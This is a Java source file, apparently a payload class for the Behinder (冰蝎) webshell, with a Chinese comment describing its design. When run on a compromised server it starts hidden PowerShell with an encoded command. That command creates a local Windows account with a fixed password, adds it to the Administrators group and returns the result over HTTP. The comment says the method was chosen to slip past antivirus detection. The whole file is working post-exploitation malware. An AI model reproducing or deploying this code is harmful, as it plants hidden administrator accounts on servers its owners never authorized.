/**
 * AddUser payload：镜像冰蝎官方 payload 契约（equals(pageContext) → 反射取上下文 → 输出流写回）。
 * 行为：java 进程内拉起 powershell.exe -EncodedCommand（base64 隐藏全部内容），
 *       脚本内走 ADSI（System.DirectoryServices.AccountManagement）建号 + 入管理员组，
 *       全程不产生 net.exe/schtasks.exe，命令行防火墙无可见敏感特征。
 * 目标 JRE 8；360 实测环境：ADSI API 层不设防（见 免杀记录/360/php.md 第 6 节）。
 */
public class AddUser extends ClassLoader implements Runnable {
    public Object Request;
    public Object Response;
    public Object Session;

    public boolean equals(Object obj) {
        try {
            this.fillContext(obj);
            String user = "t_jsp";
            String pass = "Test1234!";
            String ps = "Add-Type -AssemblyName System.DirectoryServices.AccountManagement;"
                    + "try{$c=New-Object System.DirectoryServices.AccountManagement.PrincipalContext('machine');"
                    + "$u=New-Object System.DirectoryServices.AccountManagement.UserPrincipal($c,'" + user + "','" + pass + "',$false);"
                    + "$u.Save();Write-Output 'USER-CREATED'}catch{Write-Output ('CREATE-ERR: '+$_.Exception.Message)};"
                    + "try{$g=[System.DirectoryServices.AccountManagement.GroupPrincipal]::FindByIdentity($c,'Administrators');"
                    + "$m=[System.DirectoryServices.AccountManagement.UserPrincipal]::FindByIdentity($c,'" + user + "');"
                    + "$g.Members.Add($m);$g.Save();Write-Output 'GROUP-ADDED'}catch{Write-Output ('GROUP-ERR: '+$_.Exception.Message)}";
            String enc = java.util.Base64.getEncoder().encodeToString(ps.getBytes("UTF-16LE"));
            Process p = Runtime.getRuntime().exec(new String[]{
                    "powershell.exe", "-nop", "-w", "hidden", "-ep", "bypass", "-EncodedCommand", enc});
            java.io.InputStream is = p.getInputStream();
            java.io.InputStream es = p.getErrorStream();
            java.io.ByteArrayOutputStream bo = new java.io.ByteArrayOutputStream();
            byte[] buf = new byte[4096];
            int n;
            while ((n = is.read(buf)) > 0) {
                bo.write(buf, 0, n);
            }
            while ((n = es.read(buf)) > 0) {
                bo.write(buf, 0, n);
            }
            p.waitFor();
            String result = new String(bo.toByteArray(), "GBK");
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            so.getClass().getMethod("write", new Class[]{byte[].class}).invoke(so, new Object[]{result.getBytes("UTF-8")});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
        } catch (Exception e) {
            try {
                Object resp = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
                Object w = resp.getClass().getMethod("getWriter", new Class[0]).invoke(resp, new Object[0]);
                w.getClass().getMethod("println", new Class[]{String.class}).invoke(w, new Object[]{"ADDUSER_ERR:" + e.toString()});
            } catch (Exception e2) {
            }
        }
        return true;
    }

    private void fillContext(Object obj) throws Exception {
        String cn = obj.getClass().getName();
        if (cn.indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            java.util.Map m = (java.util.Map) obj;
            this.Session = m.get("session");
            this.Response = m.get("response");
            this.Request = m.get("request");
        }
    }

    public void run() {
    }
}
